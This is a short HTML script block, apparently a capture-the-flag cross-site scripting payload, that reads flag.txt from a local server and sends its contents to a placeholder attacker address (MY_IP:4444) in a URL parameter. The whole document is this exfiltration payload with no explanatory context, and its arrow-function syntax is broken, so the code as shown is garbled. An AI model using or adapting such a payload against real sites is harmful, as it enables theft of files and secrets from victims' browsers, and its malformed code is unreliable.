<script>
  fetch('http://127.0.0.1:8080/flag.txt')
  .then(response response.text())
  .then(data { fetch('http://MY_IP:4444/?file='+ encodeURIComponent(data));
           });
</script>
